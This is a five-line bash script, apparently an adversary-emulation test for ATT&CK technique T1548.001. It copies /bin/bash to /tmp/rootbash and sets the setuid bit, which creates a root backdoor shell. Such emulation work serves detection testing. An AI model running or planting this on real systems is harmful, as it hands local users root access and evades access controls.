#!/usr/bin/env bash
# T1548.001 - Abuse Elevation Control: Setuid/Setgid
set -e
cp /bin/bash /tmp/rootbash
chmod u+s /tmp/rootbash
